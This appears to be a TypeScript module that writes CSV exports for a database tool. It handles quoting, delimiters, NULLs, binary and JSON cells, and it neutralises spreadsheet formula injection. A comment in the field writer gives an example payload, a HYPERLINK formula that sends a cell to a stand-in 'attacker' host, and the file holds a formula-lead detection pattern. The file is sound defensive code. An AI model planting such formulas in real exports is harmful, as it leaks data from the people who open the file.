/**
 * The one CSV writer in the studio.
 *
 * Every export used to build its own, and each of the three built it by wrapping
 * the value in quotes and nothing else: `"${val}"`. A single cell holding a quote,
 * a comma or a newline — ordinary contents for a `text` column — ended the field
 * early and shifted every column after it for the rest of the file. The damage is
 * silent, because the file still opens; it is the columns that are wrong.
 *
 * Same threat model as `quoteLiteral` in `src/lib/sql/values.ts` (#290): what
 * leaves here is read by another tool later, usually unattended, and every byte in
 * it is data the database held. The difference is only which grammar has to be
 * respected — RFC 4180 here, the engine's literal grammar there.
 *
 * Fields default to `,`, with `;` and tab also available; records use a single `\n`. RFC 4180 spells the
 * record separator `CRLF`; every reader that matters accepts a bare LF, and a field
 * that CONTAINS either is quoted, which is the part a reader cannot recover from.
 *
 * The one place this file is NOT faithful is `FORMULA_LEAD` below: a cell a
 * spreadsheet would read as a formula is prefixed with an apostrophe (X1). An export
 * that can execute on the machine of a reader who did not write the query is a worse
 * default than one that carries a visible apostrophe, so it is unconditional — there
 * is no setting and no checkbox, the same answer OWASP, GitHub and Google Sheets give.
 */

import { exactJson } from "@/lib/results/json-texts";
import { asBytes, binaryText } from "./binary";
import { jsonText } from "./json";

/**
 * Quotes and line breaks always require quoting. The delimiter is checked
 * separately because it is now a parameter rather than part of this pattern.
 */
const NEEDS_QUOTING = /["\r\n]/;

export type CsvDelimiter = "," | ";" | "\t";

/**
 * A value as its CSV text, before quoting.
 *
 * Absent is empty, which is how a reader spells NULL. It used to be the literal
 * text `null`/`undefined`, which reads back as a four- or nine-character string
 * and is indistinguishable from a column that genuinely holds that word.
 *
 * Exported for `/api/db/profile`, which writes a column's MIN, MAX and sample values
 * as text and has to spell a date, a binary value or a bigint the way the file does.
 */
export function renderValue(value: unknown): string {
  if (value === null || value === undefined) return "";
  if (value instanceof Date) return Number.isNaN(value.getTime()) ? "" : value.toISOString();
  // Before the object branch, and through the same module the grid renders with:
  // a `bytea`/`BLOB` value used to be written as its serialized-Buffer JSON — four
  // bytes of digits per byte of data, unrecoverable — and the file has to say what
  // the screen says.
  const bytes = asBytes(value);
  if (bytes !== undefined) return binaryText(bytes);
  // A JSON column, an array column, a document's sub-document: `String(...)` answers
  // `[object Object]` for all of them, which loses the cell entirely. Through
  // `jsonText`, because a bare `JSON.stringify` throws on a bigint or a cycle and
  // would take the whole export with it. A document whose numbers a parse changed is
  // written with the numbers the engine sent (`exactJson`), as the grid shows it.
  if (typeof value === "object") return exactJson(value) ?? jsonText(value);
  return String(value);
}

/**
 * The first characters a spreadsheet reads as the start of a formula rather than as
 * text. `\t` and `\r` are in the set because they are consumed before the character
 * after them is judged, so they smuggle a formula past a check on position 0 —
 * `\r` already forces quoting here, which says nothing about what Excel evaluates.
 */
const FORMULA_LEAD = /^[=+\-@\t\r]/;

/**
 * A number and nothing else — the leading `-` or `+` included.
 *
 * The exemption that keeps `-12.5` a number. It is exempt because the match is
 * ANCHORED at both ends: a value made only of a sign, digits, one point and an
 * exponent carries no operator, no call and no cell reference, so there is nothing
 * for a spreadsheet to evaluate but the number itself. `-1+1` and `-1-2` do not
 * match, and are neutralised. The text is tested rather than the JavaScript type
 * because a driver may hand `numeric` back as a string.
 */
const PLAIN_NUMBER = /^[+-]?(\d+(\.\d*)?|\.\d+)([eE][+-]?\d+)?$/;

/**
 * Whether a spreadsheet would read `text` as a formula: a `FORMULA_LEAD` that is not a plain
 * number. Shared with the grid's clipboard (`src/components/results-grid/clipboard.ts`), whose
 * range copy is pasted into the same spreadsheets and is guarded the same way.
 */
export function readsAsFormula(text: string): boolean {
  return FORMULA_LEAD.test(text) && !PLAIN_NUMBER.test(text);
}

/**
 * Whether `value` is a number the formula guard must let through although its text is not a
 * `PLAIN_NUMBER`: negative infinity, the one non-finite word that opens with a formula lead.
 *
 * Exempt when the cell IS a number (a JavaScript `-Infinity`) or when the column was declared
 * numeric and the cell carries the word, which is how a float crosses JSON (`non-finite.ts`).
 * A text column holding the same word keeps the apostrophe: there the word is text like any
 * other, and the guard is unconditional for text. The word itself carries no operator, call
 * or cell reference, so letting it through a numeric column opens nothing.
 */
function isNegativeInfinity(value: unknown, numericColumn: boolean): boolean {
  if (typeof value === "number") return value === Number.NEGATIVE_INFINITY;
  return numericColumn && value === "-Infinity";
}

function csvField(value: unknown, delimiter: CsvDelimiter, numericColumn = false): string {
  const text = renderValue(value);
  // The one mutation in this file. `=HYPERLINK("http://attacker/"&A1)` is data in the
  // database and a formula in Excel, LibreOffice and Google Sheets, and it runs when
  // the file is opened by someone who did not write the query. Measured on LibreOffice
  // 24.2: `=1+1` imports as a live formula, and with the apostrophe it imports as the
  // string `'=1+1`. The apostrophe stays visible in the cell; that cost is paid on
  // every value a spreadsheet would evaluate, and on no other.
  if (readsAsFormula(text) && !isNegativeInfinity(value, numericColumn)) {
    return `"'${text.replace(/"/g, '""')}"`;
  }
  return NEEDS_QUOTING.test(text) || text.includes(delimiter) ? `"${text.replace(/"/g, '""')}"` : text;
}

/**
 * One CSV record, escaped field by field. `numericColumns[i]` says the i-th value sits in a
 * column declared numeric, which only changes how `-Infinity` is written (`isNegativeInfinity`).
 */
export function csvRow(
  values: readonly unknown[],
  delimiter: CsvDelimiter = ",",
  numericColumns?: readonly boolean[],
): string {
  return values.map((value, index) => csvField(value, delimiter, numericColumns?.[index] === true)).join(delimiter);
}

/**
 * The columns an export writes: what the caller declared, or — when it has nothing
 * to declare — every key any row carries, in the order the rows first mention them.
 *
 * The union rather than the first row's keys, because a document store hands back
 * rows that do not share a shape. A field absent from row 1 would otherwise be
 * dropped from the header and, since rows used to be written from `Object.values`,
 * would also push every later value of that row one column to the left.
 */
export function resolveColumns(
  rows: readonly Record<string, unknown>[],
  declared?: readonly string[],
): readonly string[] {
  if (declared && declared.length > 0) return declared;

  const columns: string[] = [];
  const seen = new Set<string>();
  for (const row of rows) {
    for (const key of Object.keys(row)) {
      if (seen.has(key)) continue;
      seen.add(key);
      columns.push(key);
    }
  }
  return columns;
}

/**
 * One row's value for `column`.
 *
 * `Object.hasOwn` first, because `row[column]` walks the prototype chain: a header
 * naming a field this row has no own entry for — ordinary in a document store, which
 * hands back rows that do not share a shape — resolved to an INHERITED member when
 * the name happened to be one. A column called `constructor` wrote
 * "function Object() { [native code] }" into every row that lacked the field. Same
 * guard, and the same reason, as `declaredTypeOf` in `src/components/results-grid/ResultsGridView.tsx`.
 */
export function cellOf(row: Record<string, unknown>, column: string): unknown {
  return Object.hasOwn(row, column) ? row[column] : undefined;
}

/**
 * `rows` as CSV text, with a header row.
 *
 * Pass `columns` — a result's own `fields` — wherever they are known: they are what
 * the engine declared for this result, and they fix both the order and the set. Each
 * row is then read BY NAME, so a row whose keys arrive in another order, or which is
 * missing one, lands in the right columns instead of shifting the rest.
 *
 * `numericColumns` names the columns the engine declared numeric, so a `-Infinity` that
 * crossed JSON as text is written as the number it is there and not neutralised as text.
 */
export function toCsv(
  rows: readonly Record<string, unknown>[],
  columns?: readonly string[],
  delimiter: CsvDelimiter = ",",
  numericColumns?: ReadonlySet<string>,
): string {
  const header = resolveColumns(rows, columns);
  const lines = [csvRow(header, delimiter)];
  const numeric = numericColumns === undefined ? undefined : header.map((column) => numericColumns.has(column));
  for (const row of rows) {
    lines.push(
      csvRow(
        header.map((column) => cellOf(row, column)),
        delimiter,
        numeric,
      ),
    );
  }
  return lines.join("\n");
}
